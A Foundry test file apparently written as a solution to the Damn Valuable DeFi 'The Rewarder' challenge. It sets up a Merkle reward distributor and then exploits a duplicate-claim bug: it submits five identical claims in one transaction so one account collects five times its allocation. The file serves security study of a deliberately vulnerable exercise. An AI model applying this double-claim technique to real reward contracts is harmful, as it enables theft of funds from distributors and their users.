// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {TheRewarderDistributor, Claim, IERC20} from "../../src/the-rewarder/TheRewarderDistributor.sol";
import {Merkle} from "murky/Merkle.sol";

contract TheRewarderTest is Test {
    DamnValuableToken dvt;
    TheRewarderDistributor distributor;
    Merkle merkleDvt;

    address player = address(0x1337);
    address alice = address(0x1);
    
    uint256 constant ALICE_DVT_AMOUNT = 11524763827831882;
    bytes32[] leavesDvt; // Global array for leaves

    function setUp() public {
        // 1. Deploy DVT token and Distributor contract
        dvt = new DamnValuableToken();
        distributor = new TheRewarderDistributor();

        // 2. Create a fake Merkle Tree with Alice and 1 fake address
        // (Merkle requires at least 2 leaves to generate a root)
        bytes32 aliceDvtLeaf = keccak256(abi.encodePacked(alice, ALICE_DVT_AMOUNT));
        address fakeAddress = address(0x999);
        uint256 fakeAmount = 1000;
        bytes32 fakeLeaf = keccak256(abi.encodePacked(fakeAddress, fakeAmount));

        merkleDvt = new Merkle();
        leavesDvt = new bytes32[](2);
        leavesDvt[0] = aliceDvtLeaf;
        leavesDvt[1] = fakeLeaf; 
        bytes32 rootDvt = merkleDvt.getRoot(leavesDvt);

        // 3. Setup distribution
        vm.startPrank(address(this));
        dvt.approve(address(distributor), type(uint256).max);
        distributor.createDistribution(IERC20(address(dvt)), rootDvt, 1000000e18); 
        vm.stopPrank();
    }

    function test_theRewarder() public {
        vm.startPrank(alice); // Impersonate Alice
        
        uint256 spamCount = 5;
        Claim[] memory claims = new Claim[](spamCount);
        IERC20[] memory tokens = new IERC20[](1);
        tokens[0] = IERC20(address(dvt));

        // Get the proof for Alice (index 0)
        bytes32[] memory aliceProof = merkleDvt.getProof(leavesDvt, 0);

        // Spam claims with identical data
        for (uint256 i = 0; i < spamCount; i++) {
            claims[i] = Claim({
                batchNumber: 0, 
                amount: ALICE_DVT_AMOUNT,
                tokenIndex: 0,
                proof: aliceProof
            });
        }

        // Execute attack: Claim 5 times in a single tx to trigger _setClaimed bug
        distributor.claimRewards(claims, tokens);

        vm.stopPrank();
        
        // Assert Alice's balance is 5x the original amount (Proof of bug)
        assertEq(dvt.balanceOf(alice), ALICE_DVT_AMOUNT * spamCount);
    }
}
